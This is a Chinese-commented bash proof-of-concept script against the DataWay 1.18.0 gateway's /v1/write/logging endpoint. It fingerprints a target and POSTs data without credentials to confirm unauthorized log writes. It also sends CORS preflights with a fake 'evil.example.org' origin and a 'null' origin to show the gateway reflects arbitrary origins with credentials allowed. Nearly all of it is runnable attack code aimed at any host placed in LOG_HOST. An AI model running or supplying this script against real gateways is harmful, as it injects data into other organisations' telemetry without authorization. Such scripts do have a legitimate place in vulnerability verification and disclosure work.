#!/usr/bin/env bash
# DataWay 1.18.0 观测云数据网关 /v1/write/logging 未授权写入 + CORS 任意 Origin 反射
# 用法：LOG_HOST=logging-ap2.example-gw.com SITE=probe bash dataway_write_logging_unauth.sh
# 前置：零凭据；本机有代理必须 --noproxy '*'，否则会拿到代理页造成假 200。
set -u
LOG_HOST="${LOG_HOST:?set LOG_HOST}"
SITE="${SITE:-kb_probe}"
C="curl -sk --noproxy '*' --max-time 20"

echo "=== [1] 指纹判定：该路径是否由 DataWay 处理 ==="
$C -D - "https://$LOG_HOST/v1/write/logging?zz=1" -o dw_banner.html | head -n 20
echo "--- 关键字 ---"
grep -aiE 'DataWay|Version|ReleaseAt' dw_banner.html || echo "[!] 未见 DataWay 指纹，可能不是 DataWay 或路径不对"
# 判据：HTTP 404 + 正文 <title>DataWay Endpoint</title> + Version: 1.1x.x

echo
echo "=== [2] 写侧验证：零凭据 POST line-protocol（成功语义 = 200 + Content-Length: 0） ==="
$C -D - -o /dev/null -X POST "https://$LOG_HOST/v1/write/logging" \
   -H 'Content-Type: text/plain' \
   --data-binary "$SITE,site=probe v=3i 1700000000000000000"

echo
echo "=== [2b] 无校验回显验证：畸形体 / JSON 也应一律 200 空体 ==="
for BODY in '' '###not a line protocol' '{"a":1}'; do
  code=$($C -o /dev/null -w '%{http_code}/%{size_download}' -X POST "https://$LOG_HOST/v1/write/logging" \
        -H 'Content-Type: text/plain' --data-binary "$BODY")
  echo "body=[${BODY:0:24}] -> $code"
done

echo
echo "=== [3] 对照组：同前缀其它路由应有 token 校验（证明 logging 被白名单放行） ==="
$C -D - -X POST "https://$LOG_HOST/v1/write/loggingzzz" --data-binary x -o dw_ctrl.txt | head -n 5
cat dw_ctrl.txt; echo
# 判据：400 {"error_code":"dataway.emptyToken"} => token 体系存在，仅 logging 免检
#       /v1/write/metric、/v1/write/tracing 常见 404 nginx

echo
echo "=== [4] CORS：任意 Origin（含 null）反射 + Allow-Credentials:true ==="
$C -D - -o /dev/null -X OPTIONS "https://$LOG_HOST/v1/write/logging" \
   -H 'Origin: https://evil.example.org' -H 'Access-Control-Request-Method: POST' | head -n 20
$C -D - -o /dev/null -X OPTIONS "https://$LOG_HOST/v1/write/logging" \
   -H 'Origin: null' -H 'Access-Control-Request-Method: POST' | grep -i 'access-control-allow-origin' || true

echo
echo "=== 结论口径 ==="
echo "200+len=0 写入被接受（零凭据）且 CORS 反射 => 未授权遥测写入成立（写侧，无读回，不构成 RCE）"